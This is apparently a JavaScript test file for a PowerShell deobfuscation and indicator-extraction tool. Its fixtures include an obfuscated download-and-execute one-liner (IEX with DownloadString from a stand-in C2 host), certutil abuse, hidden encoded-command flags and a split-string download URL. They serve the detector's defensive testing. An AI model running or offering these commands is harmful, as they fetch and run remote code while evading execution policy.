import test from 'node:test';
import assert from 'node:assert/strict';
import { decodePowerShell } from '../extension/src/core/powershell.js';

function encodeUtf16LeBase64(str) {
  const bytes = new Uint8Array(str.length * 2);
  for (let i = 0; i < str.length; i += 1) {
    const code = str.charCodeAt(i);
    bytes[i * 2] = code & 0xff;
    bytes[i * 2 + 1] = (code >> 8) & 0xff;
  }
  let bin = '';
  for (const b of bytes) bin += String.fromCharCode(b);
  return btoa(bin);
}

test('decodePowerShell decodes UTF-16LE -EncodedCommand, cleans backticks & flags LOLBins', () => {
  const script = "I`E`X (New-Object Net.WebClient).DownloadString('https://c2.evil-ops.io/stage.ps1'); certutil.exe -urlcache";
  const b64 = encodeUtf16LeBase64(script);
  const cmd = `powershell.exe -nop -w hidden -ep bypass -enc ${b64}`;

  const res = decodePowerShell(cmd);
  assert.equal(res.ok, true);
  assert.equal(res.encoding, 'utf-16le');
  assert.ok(res.cleaned.includes('IEX (New-Object Net.WebClient).DownloadString'));
  assert.ok(res.flags.some((f) => f.label.includes('IEX')));
  assert.ok(res.flags.some((f) => f.label.toLowerCase().includes('download')));
  assert.ok(res.flags.some((f) => f.label.includes('LOLBin')));
  assert.ok(res.extractedIocs.items.some((i) => i.value === 'c2.evil-ops.io'));
});

test('decodePowerShell collapses string concatenation and decodes UTF-8 base64', () => {
  const raw = "Invoke-WebRequest ('htt'+'ps://drop.example.org/a.bin')";
  const utf8B64 = btoa(raw);
  const res = decodePowerShell(`pwsh -EncodedCommand ${utf8B64}`);
  assert.equal(res.encoding, 'utf-8');
  assert.ok(res.cleaned.includes('https://drop.example.org/a.bin'));
  assert.ok(res.extractedIocs.items.some((i) => i.value === 'drop.example.org'));
});
